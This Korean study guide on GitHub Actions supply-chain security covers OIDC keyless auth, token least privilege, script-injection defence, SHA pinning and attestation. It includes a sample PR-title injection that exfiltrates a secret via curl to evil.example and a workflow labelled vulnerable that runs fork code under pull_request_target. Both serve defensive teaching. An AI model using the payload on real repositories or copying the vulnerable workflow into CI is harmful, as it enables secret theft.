# Domain 3: OIDC 키리스 인증 및 공급망 보안 (25%)

> **핵심 목표**: 정적 장기 자격증명(Access Key)을 완전히 제거하고, `GITHUB_TOKEN` 최소 권한 제어·Script Injection 방어·Commit SHA 핀닝·Artifact Attestation(SLSA)으로 엔터프라이즈 CI/CD 공급망을 방어합니다.

---

## 1. OIDC(OpenID Connect) 키리스 클라우드 인증 아키텍처

### 1.1 정적 시크릿 대비 OIDC의 보안 우위

| 비교 항목 | 구식 정적 시크릿 (`AWS_ACCESS_KEY_ID`) | 최신 OIDC 키리스 연동 (`id-token: write`) |
| :--- | :--- | :--- |
| **자격증명 수명** | 수동 로테이션 전까지 **영구 유효** | Job 실행 동안만 유효한 **단기 STS 토큰 (15~60분)** |
| **저장소 관리** | GitHub Secrets에 평문 등록 및 주기적 교체 부담 | 저장소에 비밀 키 저장 불필요 |
| **접근 제어 세분화** | 키 1개로 모든 브랜치/환경 접근 가능 | JWT `sub` 클레임으로 **특정 Org/Repo/Branch/Environment**만 허용 |
| **감사 추적성** | CloudTrail에 단일 IAM 사용자만 기록 | `RoleSessionName`에 실행자·Run ID·Commit 추적 가능 |

### 1.2 OIDC 토큰 발급 및 검증 흐름

1. 워크플로우에 **`permissions: id-token: write`** (및 `contents: read`)를 선언합니다.
2. Job 실행 시 러너가 GitHub OIDC Provider(`https://token.actions.githubusercontent.com`)로부터 서명된 **JWT**를 발급받습니다.
3. 액션(`aws-actions/configure-aws-credentials@<SHA>`, `azure/login@<SHA>`, `google-github-actions/auth@<SHA>`)이 JWT를 클라우드 IAM STS에 제출합니다.
4. 클라우드 IAM 신뢰 정책(Trust Policy)이 **`aud`**(`sts.amazonaws.com`)와 **`sub`** 클레임을 검증한 뒤 단기 임시 토큰을 반환합니다.

```yaml
jobs:
  deploy-prod:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      id-token: write   # OIDC JWT 발급 필수 권한
      contents: read    # actions/checkout 전용 최소 권한
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Configure AWS Credentials via OIDC
        uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c265a71d2d20f41501 # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-prod-deployer
          aws-region: ap-northeast-2
```

### 1.3 클라우드 IAM `sub` 클레임 설계 패턴

- **특정 리포지토리 + `production` 환경만 허용 (가장 안전)**:
  `"token.actions.githubusercontent.com:sub": "repo:my-org/my-app:environment:production"`
- **`main` 브랜치 푸시만 허용**:
  `"token.actions.githubusercontent.com:sub": "repo:my-org/my-app:ref:refs/heads/main"`
- **와일드카드 위험성**: `repo:my-org/*`처럼 넓게 열면 같은 Org 내 테스트 리포지토리가 운영 IAM Role을 탈취할 수 있습니다.

> **🎯 실전/시험 함정**: `environment: production`이 지정된 Job에서 OIDC를 호출하면, `sub` 클레임이 `ref:refs/heads/main`이 아니라 **`environment:production`** 형식으로 바뀝니다! IAM 신뢰 정책의 `sub` 형식이 Job 설정과 어긋나면 `Not authorized to perform sts:AssumeRoleWithWebIdentity` 오류가 발생합니다.

---

## 2. `GITHUB_TOKEN` 최소 권한 모델 & `pull_request_target` 방어

### 2.1 `permissions:` 선언의 핵심 규칙

* 리포지토리/조직 기본값이 `Read and write`로 열려 있더라도, 워크플로우 또는 Job 수준에서 **`permissions:` 블록에 스코프를 하나라도 명시하면 나머지 명시하지 않은 모든 스코프는 자동으로 `none`으로 잠깁니다.**
* `permissions: {}` 또는 `permissions: read-all`을 워크플로우 최상단에 두고, 각 Job에서만 필요한 최소 권한(`contents: write`, `pull-requests: write`, `packages: write`)을 여는 것이 **최소 권한 원칙(PoLP)** 의 표준입니다.

### 2.2 `pull_request` vs `pull_request_target` (Pwn Request 취약점)

| 트리거 | 실행 컨텍스트(코드 기준) | `GITHUB_TOKEN` 권한 | 포크 PR 시 Secrets 접근 | 위험도 |
| :--- | :--- | :--- | :--- | :--- |
| **`pull_request`** | PR 병합 커밋(포크 코드) | **Read-only** | **차단 (접근 불가)** | 안전 |
| **`pull_request_target`** | **베이스 브랜치(`main`) 컨텍스트** | **Read/Write** | **허용 (치명적!)** | **매우 위험** |

```yaml
# ❌ 치명적 취약 패턴 (절대 금지!): 포크 PR의 악성 코드를 베이스 권한으로 체크아웃·실행
on: pull_request_target
steps:
  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
    with:
      ref: ${{ github.event.pull_request.head.sha }} # 공격자 코드 체크아웃!
  - run: npm test # package.json test 스크립트로 Secrets 탈취 가능
```

> **🎯 실전/시험 함정**: 포크 PR에 코멘트를 달거나 라벨을 붙이려면 `pull_request_target`을 쓰되 **절대 포크의 `head.sha`를 체크아웃하거나 빌드 스크립트를 실행하지 말아야** 합니다. 포크 코드 테스트는 `pull_request`(Read-only)에서 수행하고, 라벨/코멘트 Job은 `workflow_run`으로 분리해야 안전합니다.

---

## 3. Script Injection 방어 & 서드파티 액션 공급망 보안

### 3.1 Script Injection 원리 및 차단

* `${{ github.event.issue.title }}`, `${{ github.event.pull_request.title }}`, `${{ github.head_ref }}` 등 외부 사용자가 제어할 수 있는 컨텍스트 표현식을 `run:` 블록에 직접 삽입하면, 셸이 실행되기 전에 문자열 치환이 일어나 임의 명령 실행(RCE)이 발생합니다.
* **예시 공격**: PR 제목을 `fix"; curl -X POST -d "$SECRET" https://evil.example; echo "` 로 작성.

```yaml
# ❌ 취약한 코드
- run: echo "PR Title is ${{ github.event.pull_request.title }}"

# ✅ 안전한 코드: env 변수로 우회 전달 후 큰따옴표("$VAR")로 인용
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR Title is \"$PR_TITLE\""
```

### 3.2 40자 Commit SHA 핀닝 & 조직 허용 목록

1. **가변 태그(`@v4`)의 위험**: 액션 제작자 계정이 탈취되면 기존 `v4` 태그가 악성 커밋을 가리키도록 강제 푸시(Force Push)될 수 있습니다.
2. **불변 40자 SHA 핀닝**: `uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2`처럼 정확한 커밋 해시로 고정하고, **Dependabot (`package-ecosystem: "github-actions"`)** 으로 보안 업데이트 PR을 자동 수신합니다.
3. **Enterprise / Org Action Policy**: 조직 설정에서 *Allow actions created by GitHub*, *Allow actions by verified creators*, 또는 특정 SHA/패턴 화이트리스트(`actions/*`, `aws-actions/*`)만 허용하도록 제한할 수 있습니다.

---

## 4. Artifact Attestation, SBOM 및 SLSA Build Provenance

* **`actions/attest-build-provenance`**: 빌드된 컨테이너 이미지(Digest 기반)나 바이너리에 대해 암호화 서명된 **SLSA Build Provenance(출처 증명서)** 를 GitHub Sigstore 기반으로 생성·첨부합니다.
* **Artifact Verification (`gh attestation verify`)**: 배포 단계(또는 클러스터 Admission Controller)에서 해당 아티팩트가 실제로 신뢰할 수 있는 리포지토리와 워크플로우에서 빌드되었는지 검증합니다.
* **Secret Scanning & Push Protection**: GitHub Advanced Security(GHAS)와 연동해 워크플로우 로그 마스킹(`::add-mask::`)뿐만 아니라 코드 커밋 단계에서 API 키 유출을 사전 차단합니다.


---

## 5. 실전 GitHub Actions 거버넌스: Reusable Workflows vs Composite Actions 정밀 비교

| 비교 항목 | Reusable Workflow (`workflow_call`) | Composite Action (`using: 'composite'`) |
| :--- | :--- | :--- |
| **호출 위치** | **Job 수준 (`jobs.<id>.uses`)** | **Step 수준 (`steps[].uses`)** |
| **포함 가능 요소** | **여러 개의 Job**, 자체 `runs-on`, `environment`, `secrets` | 여러 개의 `run:` / `uses:` Step (단일 Job 내부에서 실행) |
| **Secrets 직접 접근** | `secrets: inherit` 또는 명시적 전달 가능 | **`secrets` 컨텍스트 직접 접근 불가** (반드시 `inputs:`로 전달!) |
| **저장 위치** | 반드시 `.github/workflows/*.yml` | 리포지토리 루트 또는 하위 디렉토리의 `action.yml` |
| **로그 가독성** | 호출된 각 Job과 Step이 독립 노드로 깔끔히 표시 | 단일 Step 내부에 접혀 출력 |

---

## 6. 멀티 클라우드 OIDC 신뢰 정책 실전 구성 Lab (AWS · Azure · GCP)

### 6.1 AWS IAM Trust Policy & `sub` 클레임 정밀 매칭

GitHub Actions에서 OIDC JWT를 발급받아 AWS STS `AssumeRoleWithWebIdentity` 를 호출할 때, AWS IAM Role의 신뢰 정책은 **OAuth 토큰의 `aud` 와 `sub` 클레임**을 검증합니다.

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"
      },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:my-org/payments-api:environment:production"
        }
      }
    }
  ]
}
```

### 6.2 클라우드별 OIDC 연동 비교 및 Custom OIDC Subject Claim

| 클라우드 | 공식 OIDC 인증 액션 | 신뢰 대상 리소스 | `sub` 클레임 커스터마이징 지원 |
| :--- | :--- | :--- | :--- |
| **AWS** | `aws-actions/configure-aws-credentials@<SHA>` | IAM OIDC Identity Provider + IAM Role | Organization / Repository REST API로 `include_claim_keys` 커스터마이징 가능 (예: `job_workflow_ref`, `repository_owner_id`) |
| **Azure** | `azure/login@<SHA>` | Entra ID App Registration / Managed Identity (**Federated Credentials**) | 동일 `sub` 형식 (`repo:org/repo:environment:prod`) |
| **GCP** | `google-github-actions/auth@<SHA>` | **Workload Identity Federation** (Pool + Provider) | CEL 조건식(`attribute.repository_owner == 'my-org'`)으로 세밀한 매핑 가능 |

- **OIDC `job_workflow_ref` 검증의 중요성**: 조직에서 보안 감사가 완료된 **중앙 Reusable Workflow를 경유할 때만** 프로덕션 IAM Role을 허용하려면, `sub` 클레임 템플릿에 `job_workflow_ref` (예: `my-org/security-ci/.github/workflows/deploy.yml@refs/heads/main`)를 포함시켜 개발자가 자기 브랜치 워크플로우를 임의로 고쳐 클라우드 권한을 획득하는 것을 원천 봉쇄할 수 있습니다.

---

## 7. GitHub Advanced Security(GHAS), CodeQL & SARIF 보안 게이트

### 7.1 CI/CD 파이프라인 내 4대 보안 스캔 계층

| 스캔 유형 | 검사 대상 | 대표 도구 / GitHub 네이티브 기능 | PR 차단 시점 |
| :--- | :--- | :--- | :--- |
| **SAST** (정적 분석) | 소스코드 내 데이터 흐름(SQLi, XSS, SSRF, Path Traversal) | **CodeQL** (`github/codeql-action`), Semgrep | PR 생성/푸시 시 SARIF 업로드 후 Code Scanning Alert 차단 |
| **SCA** (소프트웨어 구성 분석) | 오픈소스 서드파티 패키지(`package.json`, `pom.xml`, `go.mod`) 취약점 | **Dependabot Alerts**, **Dependency Review Action** | PR에서 신규 취약 패키지 유입 시 `actions/dependency-review-action` 으로 즉시 실패 처리 |
| **Secret Scanning** | 소스코드·커밋·Git 히스토리에 실수로 포함된 API 키/토큰 | **GHAS Secret Scanning + Push Protection** | `git push` 시점에 원격 저장소가 푸시 자체를 거절(Pre-receive 차단) |
| **Container / IaC Scan** | Dockerfile, OS 패키지, Terraform/K8s 매니페스트 오설정 | **Trivy**, Checkov, Grype (SARIF 출력) | 이미지 푸시 전 게이트에서 Critical CVE 차단 |

### 7.2 CodeQL + Dependency Review + SARIF 통합 워크플로우 Lab

```yaml
name: Security Gate (CodeQL & Dependency Review)
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

permissions:
  contents: read
  security-events: write  # CodeQL / Trivy SARIF 결과를 GitHub Security 탭에 업로드하는 최소 권한
  pull-requests: read

jobs:
  dependency-review:
    if: github.event_name == 'pull_request'
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/dependency-review-action@3b139cfc5fae8b618d3eae3675e383bb1769c019 # v4.5.0
        with:
          fail-on-severity: high
          deny-licenses: GPL-3.0, AGPL-3.0

  codeql-analyze:
    runs-on: ubuntu-24.04
    strategy:
      fail-fast: false
      matrix:
        language: ['javascript-typescript', 'python']
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: github/codeql-action/init@ff0a06e83cb2de871e5a09832bc6a81e7276941f # v3.28.1
        with:
          languages: ${{ matrix.language }}
          queries: security-extended
      - uses: github/codeql-action/autobuild@ff0a06e83cb2de871e5a09832bc6a81e7276941f # v3.28.1
      - uses: github/codeql-action/analyze@ff0a06e83cb2de871e5a09832bc6a81e7276941f # v3.28.1
```

---

## 8. 조직 거버넌스: Repository Rulesets, Action Policy & GitHub App 토큰

### 8.1 Legacy Branch Protection vs Repository Rulesets

- **Repository Rulesets (신규 표준)**: 단일 리포지토리뿐만 아니라 **Organization 전체**에 걸쳐 다수의 브랜치 패턴(`main`, `release/*`)과 태그 보호(`v*`)를 계층적(Layered)으로 강제할 수 있습니다.
- **Evaluate Mode (평가 모드)**: 새 보안 규칙을 적용하기 전, 실제로 병합을 막지 않고 "규칙을 켰다면 몇 건이 차단되었을지" 감사 로그로 미리 검증할 수 있습니다.
- **Bypass List**: 특정 GitHub App(릴리스 자동화 봇)이나 Admin 팀만 예외적으로 보호 브랜치에 버전 범프 커밋을 푸시할 수 있도록 허용합니다.

### 8.2 `GITHUB_TOKEN` vs GitHub App Installation Token vs Fine-Grained PAT 심화

1. **기본 `GITHUB_TOKEN` 의 한계 2가지**:
   - 현재 실행 중인 **단일 리포지토리 외부**(예: 별도의 GitOps Manifest 리포지토리, 공용 Private Action 리포지토리)에 접근할 수 없습니다.
   - `GITHUB_TOKEN` 으로 태그를 푸시하거나 PR을 열어도 **무한 루프 방지 정책 때문에 후속 GitHub Actions 워크플로우가 트리거되지 않습니다**.
2. **엔터프라이즈 해결책 — `actions/create-github-app-token`**:
   - 퇴사 위험이 있는 개인 PAT 대신, 조직에 설치된 **GitHub App(Private Key + App ID)** 으로 단기(1시간 유효) Installation Token을 동적 발급합니다.
   - 필요한 최소 리포지토리 목록(`repositories: ["gitops-manifests"]`)과 최소 권한만 스코프 제한해 발급하므로 보안과 자동화 연속성을 모두 충족합니다.

### 8.3 Organization / Enterprise Actions 허용 정책 4단계

1. **Allow all actions**: 모든 퍼블릭 액션 허용(공급망 사고 위험 최고 — 비권장).
2. **Disable actions**: 조직 전체 Actions 실행 차단.
3. **Allow local actions only**: 동일 리포지토리/조직 내의 액션만 허용(가장 보수적).
4. **Allow select actions (엔터프라이즈 표준)**:
   - *Allow actions created by GitHub* (`actions/*`) 체크
   - *Allow actions by Marketplace verified creators* 체크
   - *Require actions to be pinned to a full-length commit SHA* 체크 (GitHub Enterprise 정책으로 `@v4` 가변 태그 사용 자체를 런타임에 차단!)

---

## 9. 공급망 무결성 검증 & Domain 3 트러블슈팅 플레이북

### 9.1 SLSA Provenance & SBOM 검증 실전 CLI

```bash
# 1. GitHub CLI로 컨테이너 이미지의 SLSA Build Provenance 서명 및 빌드 출처 검증
gh attestation verify oci://ghcr.io/my-org/checkout-api@sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08 \
  --owner my-org \
  --signer-workflow my-org/checkout-api/.github/workflows/release.yml

# 2. 다운로드한 릴리스 바이너리의 출처 증명 검증
gh attestation verify ./dist/my-cli-linux-amd64 --repo my-org/my-cli
```

### 9.2 Domain 3 보안 장애 트러블슈팅 & 시험 함정

| 장애 / 보안 취약 현상 | 원인 분석 | 정답 해결책 |
| :--- | :--- | :--- |
| AWS OIDC 인증 시 `Not authorized to perform sts:AssumeRoleWithWebIdentity` 발생 | ① `permissions: id-token: write` 누락, ② Job에 `environment: prod` 가 걸려 `sub` 클레임이 `ref:...` 에서 `environment:prod` 로 변경되었는데 IAM Trust Policy는 `ref:` 만 허용 | `permissions: id-token: write` 확인 및 IAM Trust Policy `sub` 조건을 `repo:org/repo:environment:prod` 로 일치시킴 |
| 워크플로우 최상단에 `permissions: contents: read` 만 적었더니 갑자기 `github-script` PR 코멘트 작성이 `403 Resource not accessible by integration` 으로 실패 | `permissions:` 에 하나라도 스코프를 명시하면 **명시하지 않은 나머지 모든 스코프(`pull-requests` 등)가 `none` 으로 닫힘** | 해당 Job에 `pull-requests: write` 명시 추가 |
| `pull_request_target` 워크플로우에서 포크 PR 체크아웃 후 `npm run lint` 실행 시 리포 Secrets 탈취 위험 지적됨 | 공격자가 포크 PR의 `package.json` 또는 `.eslintrc.js` 에 악성 셸 명령을 심으면 베이스 브랜치 Secrets 환경에서 실행됨 (**Pwn Request**) | 포크 코드 실행은 `pull_request`(Secrets 없음, Read-only 토큰)에서 수행하고, 라벨/코멘트 Job은 `workflow_run` 으로 분리 |
| `if: ${{ secrets.DEPLOY_ENABLED == 'true' }}` 작성 시 워크플로우 문법 오류 발생 | GitHub Actions는 보안 및 평가 시점 규칙상 **Job/Step `if:` 표현식에서 `secrets` 컨텍스트 직접 참조를 금지** | 민감하지 않은 플래그는 `vars.DEPLOY_ENABLED` 로 이관하여 `if: vars.DEPLOY_ENABLED == 'true'` 사용 |

---

## 10. 시크릿 수명주기 관리, 외부 Vault 연동 & 감사 로깅 심화

### 10.1 HashiCorp Vault / AWS Secrets Manager 동적 시크릿 통합

GitHub Repository/Environment Secrets는 정적 키-값 저장소이므로, 수동 교체(Rotation) 부담을 없애려면 **OIDC + 외부 시크릿 매니저(HashiCorp Vault, AWS Secrets Manager, Azure Key Vault)** 패턴을 결합합니다.

1. 워크플로우가 `id-token: write` 로 OIDC JWT를 발급받습니다.
2. `hashicorp/vault-action` 또는 `aws-actions/aws-secretsmanager-get-secrets` 가 JWT를 제시해 인증합니다.
3. Vault가 해당 Job의 수명 동안만 유효한 **동적 DB 자격증명(Dynamic DB Lease)** 또는 API 토큰을 반환하고, 액션이 자동으로 `::add-mask::` 를 적용해 로그 노출을 차단합니다.
4. Job 종료 시 Lease가 자동 만료되므로 GitHub 측에 장기 비밀번호를 저장할 필요가 없습니다.

### 10.2 로그 마스킹 우회 방지 및 Dependabot 시크릿 스코프 함정

- **로그 마스킹 한계**: GitHub Actions는 등록된 `secrets.*` 평문과 정확히 일치하는 문자열만 `***` 로 치환합니다. 만약 스크립트 내부에서 시크릿을 `base64` 인코딩하거나 JSON/URL 인코딩, 역순 문자열 변환 후 `echo` 하면 **마스킹 없이 평문 그대로 로그에 노출**됩니다! 가공된 토큰이나 동적 생성 비밀값은 출력 전 반드시 `echo "::add-mask::$DERIVED_VAL"` 을 선행해야 합니다.
- **Dependabot PR의 시크릿 접근 제한**: Dependabot이 생성한 PR은 보안상 포크 PR과 동일하게 취급되어 **일반 Repository Secrets에 접근할 수 없으며**, 리포지토리 설정의 **Dependabot Secrets** 에 별도로 등록된 값만 읽을 수 있습니다. 또한 `pull_request` 이벤트 실행 시 `GITHUB_TOKEN` 도 읽기 전용으로 제한됩니다.
- **OIDC 토큰 재사용 방지**: GitHub가 발급하는 OIDC JWT의 유효 시간은 수 분 이내로 매우 짧으며, `jti`(JWT ID)와 `sub`/`aud` 클레임으로 발행 리포지토리·실행 ID(`run_id`)·환경(`environment`)이 고정되므로 타 리포지토리에서 가로채도 재사용이 차단됩니다.
- **Code Signing & Cosign Keyless Signing**: `sigstore/cosign` 과 GitHub OIDC(`id-token: write`)를 결합하면 별도의 장기 GPG/Cosign 개인키를 관리하지 않고도 컨테이너 이미지에 암호화 서명을 부여하고, Kubernetes Admission Controller(Kyverno / OPA Gatekeeper)에서 배포 전 서명 검증을 강제할 수 있습니다.
- **GitHub Actions Security Hardening 5대 체크리스트**: ① 모든 Job 최소 `permissions:` 선언(`contents: read`), ② 모든 외부 액션 40자 Commit SHA 핀닝, ③ 사용자 입력(`github.event.*`)은 `env:` 경유 참조로 Script Injection 차단, ④ 포크 PR 테스트(`pull_request`)와 코멘트/라벨(`workflow_run`) 분리, ⑤ 클라우드 배포는 정적 키 대신 OIDC + `environment` 보호 규칙 적용.
- **Artifacts & Cache Isolation**: 퍼블릭 리포지토리의 포크 PR은 베이스 브랜치(`main`) 캐시를 읽을 수는 있지만 새 캐시를 덮어쓰거나 다른 PR로 유출할 수 없도록 **브랜치 스코프 격리(Cache Scoping)** 가 자동 적용됩니다. 또한 포크 PR 아티팩트를 `workflow_run` 에서 다운로드해 처리할 때는 절대 그 안의 스크립트를 실행하지 말고 JSON/XML 텍스트 리포트 데이터만 안전하게 파싱해야 합니다.
